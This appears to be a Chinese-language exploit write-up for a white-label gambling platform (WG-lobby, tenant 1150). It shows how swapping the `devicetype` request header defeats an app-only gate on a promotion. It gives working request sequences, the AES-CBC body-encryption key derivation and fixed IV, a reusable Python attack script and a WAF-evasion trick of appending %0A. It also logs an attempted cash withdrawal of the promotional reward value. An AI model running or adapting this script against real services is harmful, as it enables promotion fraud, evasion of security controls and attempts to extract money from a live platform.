# WG-lobby 系白标资金盘（siteCode=1150）砍一刀活动：`devicetype` 单头绕过「仅 APP 领取」设备门

## 一句话
`POST /hall/api/active/chop_one_knife_new_turn` 的「APP 专属、网页不可领」门只看请求头 `devicetype`：
默认 `devicetype:3`（PC_H5）恒回 `code=0 / errorCode=41040`「Download app and log in、webpage to claim now!」；
**同一会话、同一体，只把头改成 `devicetype:2`（ANDROID_APP）** 即 `code=1` 成功，直接消耗账号自带 1 次转盘机会、
把砍价奖值从基线推进到 `97.25/100`。

> 同族已有条目：`wg-lobby-hall-returngold-devicetype-header-device-gate-bypas`（101 租户 `/active/returnGold/recv`）。
> 机制同源，但本条是**另一个端点 + 另一套错误码语义**：returnGold 系门用 `999003/4104999003`、`41040` 表示「已进业务层」；
> 本 1150 砍一刀活动门**直接回 `41040`**——看到 41040 不要当成已绕过。

## 前置条件
- `/hall` 前缀可达（源站 IP 或同池落地域直连；有系统代理时务必 `--noproxy '*'` / `requests trust_env=False`，否则拿到代理页造成假 200）。
- 一个普通会员会话（该平台可自注册，不需要后台/管理员）：
  - `token: <session_key>`
  - `siteCode: <租户号>`，本例 `1150`；`currency: <该租户启用币种>`，本例 `CNY`
  - `x-version: 9`、`x-data-mode: chipher`
- 请求体信封 AES-128-CBC：
  - `key = md5(session_key + uid)[:16]`（**十六进制字符串**前 16 个字符）
  - `IV = b"5421698523412578"`（固定 ASCII，不是 hex 解码）
  - 明文 `{"activeId":152}`，`base64(ciphertext)` 作 body
- 账号对目标活动有参与资格（本例：新号绑定银行卡后 `activeId=152` 自带 `total_lottery_count=1`）。

## 复现步骤（单变量对照）

### 0) 基线
```
POST /hall/api/active/get
头: siteCode: 1150  currency: CNY  token: <SK>  x-version: 9  x-data-mode: chipher  devicetype: 3
体: base64(AES-CBC({"activeId":152}))
```
```
{"code":1,"data":{"activeData":{"total_lottery_count":1,"current_lottery_count":0,"chop_one_knife_id":0}}}
```
记录 `total / current / chop_one_knife_id`，作为后续判「是否真实消耗」的锚点。

### 1) 阴性对照：网页会话被设备门挡住
```
POST /hall/api/active/chop_one_knife_new_turn
头: 同上，devicetype: 3
体: base64(AES-CBC({"activeId":152}))
```
```
HTTP 200 / 180B
{"code":0,"errorCode":41040,
 "msg":"Congratulations! You've met the requirements. Just one more step. Download app and log in、webpage to claim now!"}
```

### 2) 只改 devicetype 即绕过
```
同一端点、同一会话、同一体；仅请求头 devicetype: 2（ANDROID_APP）
```
```
HTTP 200 / 1004B
{"code":1,"msg":"返回成功","data":{
  "amount":97.25,"award":100,"firstAwardValue":97.25,
  "chopOneKnifeId":11084422,
  "totalLotteryCount":1,"currentLotteryCount":1,
  "nextTaskPromotionCount":1,"nextTaskRechargeCount":100}}
```
`devicetype:1` / `4` / `6` 亦属白名单值族（该活动 `receiveDeviceType="1,2,5,6,4"`，不含 `3`），但 `2` 已足够。

### 3) 后果持久化（判「真实推进」而非仅回包好看）
```
POST /hall/api/active/get  头 devicetype: 2  体 {"activeId":152}
```
```
total_lottery_count=1, current_lottery_count=1   ← 0→1，账号自带机会被真实消耗
chop_one_knife_id=11084422
SubTaskData.currentAwardValue=97.25
```

### 4) 边界：门后还有真实业务条件，未直接产生余额
```
POST /hall/api/gameCenter/gold  {}                 → {"code":1,"game_gold":0,"bonus":"0","totalGold":"0"}
POST /hall/api/finance/certify/cashV3
  体: {"money":"97.25","id":"0","isWallet":false,"passwd":"<REDACTED>",
       "twoStepVerifyInfo":null,"withdrawResetBonus":2,"authVerify":{},
       "withdrawToRechargeType":true}               → {"code":0,"errorCode":41050,"msg":"User withdrawal funds insufficient"}
POST /hall/api/finance/certify/withdrawTaskList    → totalCount=0, list:[]
```
再砍/领取继续被门后任务挡住：
```
POST /hall/api/active/chop_one_knife_new_again         {"activeId":152}                                    → 41040 "repeat_type only one single"
POST /hall/api/active/chop_one_knife_sub_task_receive  {"chop_one_knife_id":11084422}                        → 41040 "Operaten Failed(error : 41307cb4aeb69cee)"
```
即奖值停在 `97.25/100`，差 2.75，下一步要求 `nextTaskPromotionCount=1`（1 次推广/邀请）**或** `nextTaskRechargeCount=100`（充值 100）——这是真实业务条件，不是设备头可绕。
**结论口径**：只报「设备准入绕过 + 活动次数被消耗 + 奖值推进」，不报资金损失。

## 可复用脚本骨架
```python
# -*- coding: utf-8 -*-
import base64, hashlib, json, requests
from Crypto.Cipher import AES
from Crypto.Util.Padding import pad

IV = b"5421698523412578"

def enc(session_key, uid, obj=None):
    key = hashlib.md5((session_key + str(uid)).encode()).hexdigest()[:16].encode()
    pt = json.dumps(obj or {}, separators=(",", ":")).encode()
    ct = AES.new(key, AES.MODE_CBC, IV).encrypt(pad(pt, 16))
    return base64.b64encode(ct).decode()

def call(base, site_code, currency, sk, uid, path, obj, devicetype=3, timeout=20):
    h = {
        "siteCode": site_code, "currency": currency,
        "token": sk, "x-version": "9", "x-data-mode": "chipher",
        "devicetype": str(devicetype), "Content-Type": "application/json",
    }
    s = requests.Session(); s.trust_env = False; s.verify = False
    r = s.post(base + path, headers=h, data=enc(sk, uid, obj), timeout=timeout)
    try:
        return r.status_code, r.json()
    except Exception:
        return r.status_code, {"raw": r.text[:400]}

# base = "https://<host>"; sk = "<session_key>"; uid = "<uid>"
# print(call(base, "1150", "CNY", sk, uid, "/hall/api/active/get", {"activeId": 152}, 3))
# print(call(base, "1150", "CNY", sk, uid, "/hall/api/active/chop_one_knife_new_turn", {"activeId": 152}, 3))  # 期望 41040 Download app
# print(call(base, "1150", "CNY", sk, uid, "/hall/api/active/chop_one_knife_new_turn", {"activeId": 152}, 2))  # 期望 code=1
# print(call(base, "1150", "CNY", sk, uid, "/hall/api/active/get", {"activeId": 152}, 2))                     # 读回 current 0->1
```

## 判据
- **成立**：同一会话/端点/体，`devicetype:3` → `41040` + msg 含 `Download app`；仅换 `devicetype:2` → `code=1`，且 `active/get` 读回 `current_lottery_count` 增加、`chop_one_knife_id` 非 0、`currentAwardValue` 前进。
- **不成立/无效**：换头后仍 `41040` 同一文案（该租户白名单不含此值，或账号无该活动资格）；`code=1` 但 `active/get` 计数和 chop id 不变（多半打到了缓存/别的活动配置，核 `activeId`）。
- **收益面**：只到「设备准入绕过 + 活动次数消耗」。是否真能变现取决于门后任务（推广/充值）与平台是否放款，未验证前不要写成资金损失。

## 失败时的常见原因
| 现象 | 原因 / 处理 |
|---|---|
| 换 devicetype 仍 41040 + Download app | 该活动 `receiveDeviceType` 不含此值；先通过活动详情/summary 读真实白名单，再挑 1/2/4/6 中命中的值 |
| HTTP 403 且 body 极短 | 被边缘规则拦，补 `x-version:9`，必要时路径尾部加 `%0A` |
| 返回 HTML 或代理页 | 请求走了系统代理：`requests` 用 `trust_env=False`，`curl` 加 `--noproxy '*'` |
| 解密报错 / body 不认 | key 派生错：必须是 `md5(session_key+uid)` 十六进制**字符串**前 16 位；IV 是固定 ASCII `5421698523412578` |
| 41040 `repeat_type only one single` | 该账号该活动已砍过一刀（本手法一次性的），换号或换活动验证 |
| 41050 `User withdrawal funds insufficient` | 奖值不是可提余额；确认 `gameCenter/gold` 是否位移，别把活动奖值当现金 |

## 复现产物（本次）
- 矩阵：`appgate_chop/appgate_matrix.md`（单变量对照表、门后阻塞、变现尝试）
- 脚本与原始回包：`i11760/{appgate.py,again.py,subrecv.py,close.py,run_*.json}`
- 请求计数：共 16 次（baseline 2 + v1 3 + again 4 + subrecv 4 + close 4），仅用 1 个自铸号，未重放/未刷。